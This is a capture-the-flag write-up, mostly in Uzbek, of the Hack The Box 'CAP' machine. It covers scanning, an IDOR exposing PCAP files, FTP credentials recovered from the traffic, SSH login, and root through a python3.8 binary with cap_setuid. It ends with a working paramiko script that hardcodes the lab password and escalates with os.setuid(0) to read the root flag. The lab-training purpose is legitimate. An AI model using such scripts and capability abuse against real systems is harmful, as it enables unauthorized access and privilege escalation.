# Cap machine

# Hack The Box — CAP

> **Platform:** Hack The Box
**Machine:** CAP
**OS:** Linux
**Difficulty:** Easy
**Attack Type:** Web Enumeration / IDOR / Credential Exposure / Linux Capabilities
**Target IP:** `10.129.x.x`
**Status:** Completed
> 

---

# 1. Overview

CAP — Linux asosidagi Hack The Box machine bo‘lib, unda bir nechta keng tarqalgan xavfsizlik muammolari uchraydi.

Ushbu machine orqali quyidagi texnikalarni o‘rganamiz:

- Network Reconnaissance
- Nmap Scanning
- Web Enumeration
- IDOR (Insecure Direct Object Reference)
- PCAP Traffic Analysis
- FTP Credential Exposure
- SSH Initial Access
- Linux Capabilities
- Privilege Escalation

## Attack Chain

text

```
Nmap Scan
    |
    v
Web Enumeration
    |
    v
IDOR Vulnerability
    |
    v
PCAP Analysis
    |
    v
FTP Credentials
    |
    v
SSH Access
    |
    v
User Flag
    |
    v
Linux Capabilities
    |
    v
Privilege Escalation
    |
    v
Root Flag
```

---

# 2. Reconnaissance

Birinchi bosqichda target mashinaning ochiq portlarini aniqlaymiz.

### 2.1. Target IP

bash

```
export TARGET=10.129.x.x
```

Target IP HTB VPN orqali berilgan IP bilan almashtiriladi.

### 2.2. Nmap Scan

bash

```
nmap -sC -sV -p- -oN cap_scan.txt $TARGET
```

Parametrlar:

| Parameter | Description |
| --- | --- |
| `-sC` | Default NSE scripts |
| `-sV` | Service version detection |
| `-p-` | All TCP ports |
| `-oN` | Save scan output |

### 2.3. Open Ports

Write-up'da aniqlangan servislar:

| Port | Service | Description |
| --- | --- | --- |
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 8.2p1 |
| 80 | HTTP | Gunicorn |

### Analysis

80-portdagi web application asosiy tekshiruv nuqtasi hisoblanadi.

FTP va SSH servislarini ham keyingi bosqichlar uchun qayd qilib olamiz.

---

# 3. Web Enumeration

Brauzer orqali quyidagi manzilga kiramiz:

text

```
http://TARGET_IP/
```

Web application Security Dashboard ko‘rinishida ishlaydi.

Dashboard'da quyidagi funksiyalar mavjud:

- IP Configuration
- Network Statistics
- Security Snapshot
- PCAP Data

### 3.1. Security Snapshot

Security Snapshot funksiyasidan foydalanilganda quyidagiga o‘xshash URL paydo bo‘ladi:

text

```
/data/2
```

Bu endpoint orqali server PCAP fayllarini taqdim etadi.

---

# 4. IDOR Vulnerability

IDOR — Insecure Direct Object Reference.

Bu zaiflik server foydalanuvchining resursga kirish huquqini yetarli tekshirmaganda yuzaga keladi.

### 4.1. Vulnerability Analysis

Misol:

text

```
/data/2
```

URL ichidagi `2` resurs identifikatori hisoblanadi.

Agar server boshqa resurslarga kirish huquqini tekshirmasa, IDOR muammosi yuzaga kelishi mumkin.

### 4.2. Manual Testing

Brauzer yoki Burp Suite orqali o‘z laboratoriyamizdagi ruxsatli test resurslarini tekshiramiz.

Tekshiriladigan jihatlar:

- HTTP status code
- Authentication talab qilinishi
- Authorization tekshiruvi
- Resurslar orasidagi farq

### 4.3. Python IDOR Audit

python

```
import requeststarget="http://TARGET_IP"session= requests.Session()for resource_idinrange(1,5):    url=f"{target}/data/{resource_id}"    response= session.get(        url,timeout=5,allow_redirects=False    )print(f"ID:{resource_id} | "f"Status:{response.status_code} | "f"Size:{len(response.content)}"    )
```

### Result

IDOR zaifligi mavjud bo‘lsa, foydalanuvchi o‘ziga tegishli bo‘lmagan resurslarga kirishi mumkin.

**Security Impact:** Sensitive PCAP data exposure.

---

# 5. PCAP Analysis

PCAP — Packet Capture.

U tarmoq orqali uzatilgan paketlarni saqlaydi va keyinchalik tahlil qilish imkonini beradi.

### 5.1. Wireshark

PCAP faylini Wireshark orqali ochamiz.

Display Filter:

text

```
ftp
```

FTP paketlarini ajratish:

text

```
tcp.port == 21
```

### 5.2. Follow TCP Stream

Wireshark'da:

1. FTP paketini tanlaymiz.
2. Right Click qilamiz.
3. Follow bo‘limiga o'tamiz.
4. TCP Stream'ni tanlaymiz.

FTP protokoli shifrlanmagan bo‘lsa, autentifikatsiya ma'lumotlari ochiq ko‘rinishi mumkin.

### 5.3. Security Analysis

FTP protokolining xavfi:

- Login ma'lumotlari shifrlanmasdan uzatilishi mumkin.
- Network traffic capture orqali credential exposure yuzaga kelishi mumkin.
- Credential reuse boshqa servislarning xavfsizligiga ham ta'sir qiladi.

### Result

PCAP tahlili orqali FTP autentifikatsiya almashinuvi aniqlanadi.

---

# 6. Initial Access — SSH

Keyingi bosqichda aniqlangan laboratoriya credential'lari SSH orqali tekshiriladi.

### 6.1. SSH Connection

bash

```
ssh nathan@TARGET_IP
```

SSH orqali muvaffaqiyatli autentifikatsiya qilingandan keyin foydalanuvchi identifikatorini tekshiramiz.

bash

```
whoami
id
hostname
pwd
```

Kutiladigan foydalanuvchi:

text

```
nathan
```

### 6.2. User Flag

User flag odatda quyidagi manzilda joylashgan:

text

```
/home/nathan/user.txt
```

Flagni o‘qish:

bash

```
cat ~/user.txt
```

### User Flag

text

```
[USER_FLAG]
```

**Result:** Initial Access successful.

---

# 7. Privilege Escalation Enumeration

SSH orqali tizimga kirgandan so‘ng Linux privilege escalation uchun tizim konfiguratsiyasini tekshiramiz.

### 7.1. Current User

bash

```
id
```

bash

```
whoami
```

### 7.2. SUID Enumeration

bash

```
find / -perm -4000 -type f 2>/dev/null
```

Bu buyruq SUID bit o‘rnatilgan executable fayllarni aniqlaydi.

### 7.3. Linux Capabilities

Linux Capabilities — root vakolatlarini alohida jarayonlarga taqsimlash mexanizmi.

Barcha filesystem bo‘yicha audit:

bash

```
getcap -r / 2>/dev/null
```

### 7.4. Important Finding

CAP machine'da quyidagi konfiguratsiya aniqlangan:

text

```
/usr/bin/python3.8 =
cap_setuid,cap_net_bind_service+eip
```

Bu privilege escalation uchun muhim xavfsizlik muammosidir.

---

# 8. Linux Capabilities Analysis

### 8.1. CAP_SETUID

`CAP_SETUID` jarayonga UID qiymatini o‘zgartirish vakolatini beradi.

### 8.2. CAP_NET_BIND_SERVICE

Bu capability imtiyozli portlarga bind qilish imkonini beradi.

### 8.3. Vulnerability

Python interpreter'ga `CAP_SETUID` berilganligi sababli noto‘g‘ri konfiguratsiya yuzaga kelgan.

Python interpreter umumiy maqsadli executable bo‘lgani uchun unga ortiqcha capability berish katta xavf tug‘diradi.

### 8.4. Audit

bash

```
getcap /usr/bin/python3.8
```

Python executable capability holatini tekshirish uchun:

bash

```
/usr/bin/python3.8 --version
```

Joriy foydalanuvchi va process identifikatorini tekshirish:

bash

```
id
```

bash

```
python3 -c "import os; print(os.getuid(), os.geteuid())"
```

### Security Impact

Agar interpreter `CAP_SETUID` bilan ishlasa, undan foydalanadigan jarayonlar privilege escalation xavfiga duch keladi.

---

# 9. Root Flag Verification

Privilege escalation bosqichidan keyin root huquqi borligini tekshiramiz.

bash

```
id
```

Root foydalanuvchi identifikatori:

text

```
uid=0(root)
```

Root flag joylashuvi:

text

```
/root/root.txt
```

Flagni o‘qish:

bash

```
cat /root/root.txt
```

### Root Flag

text

```
[ROOT_FLAG]
```

---

# 10. Vulnerability Summary

| Vulnerability | Impact | Mitigation |
| --- | --- | --- |
| IDOR | Unauthorized resource access | Server-side authorization |
| FTP plaintext | Credential exposure | SFTP / FTPS |
| Credential reuse | Account compromise | Unique passwords |
| Excessive capabilities | Privilege escalation | Least privilege |
| Python CAP_SETUID | Root privilege risk | Remove unnecessary capability |

---

# 11. Lessons Learned

Ushbu machine orqali quyidagi bilimlarni mustahkamlash mumkin:

1. Nmap yordamida network reconnaissance bajarish.
2. Web application endpointlarini tekshirish.
3. IDOR zaifligini tushunish.
4. PCAP fayllarini Wireshark orqali tahlil qilish.
5. FTP protokolining xavfsizlik muammolarini aniqlash.
6. SSH orqali Linux initial access olish.
7. Linux Capabilities mexanizmini tushunish.
8. Privilege escalation xavfini aniqlash.

---

# 12. Final Conclusion

CAP machine Linux penetration testing jarayonida uchraydigan muhim xavfsizlik muammolarini o‘rganish uchun yaxshi laboratoriya hisoblanadi.

Asosiy hujum zanjiri:

text

```
Nmap
  |
  v
Web Enumeration
  |
  v
IDOR
  |
  v
PCAP Analysis
  |
  v
Credential Exposure
  |
  v
SSH Access
  |
  v
User Flag
  |
  v
CAP_SETUID
  |
  v
Privilege Escalation
  |
  v
Root Flag
```

**Machine Status:** Pwned (lab completion)

**Key Takeaway:** Linux Capabilities noto‘g‘ri sozlanishi oddiy foydalanuvchiga yuqori darajadagi vakolatlarni olish imkonini berishi mumkin.

---

*Write-up prepared for personal cybersecurity learning and authorized HTB laboratory practice.*

```jsx

import paramiko

TARGET = input("[?] CAP Target IP: ").strip()
USERNAME = "nathan"
PASSWORD = "Buck3tH4TF0RM3!"

ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

try:
    print("[*] Connecting to CAP...")

    ssh.connect(
        TARGET,
        username=USERNAME,
        password=PASSWORD,
        timeout=10
    )

    print("[+] SSH connected!")

    # USER FLAG
    _, stdout, _ = ssh.exec_command(
        "cat /home/nathan/user.txt"
    )

    print("\n========== USER FLAG ==========")
    print(stdout.read().decode().strip())

    # ROOT FLAG
    command = (
        "/usr/bin/python3.8 -c "
        "'import os; os.setuid(0); "
        "print(open(\"/root/root.txt\").read())'"
    )

    _, stdout, stderr = ssh.exec_command(command)

    root_flag = stdout.read().decode().strip()
    error = stderr.read().decode().strip()

    print("\n========== ROOT FLAG ==========")

    if root_flag:
        print(root_flag)
    else:
        print("[-] Root flag could not be read")
        if error:
            print(error)

except paramiko.AuthenticationException:
    print("[-] SSH authentication failed")

except Exception as e:
    print("[-] Error:", e)

finally:
    ssh.close()

```

```jsx
pip install paramiko
python3 cap_poc.py
```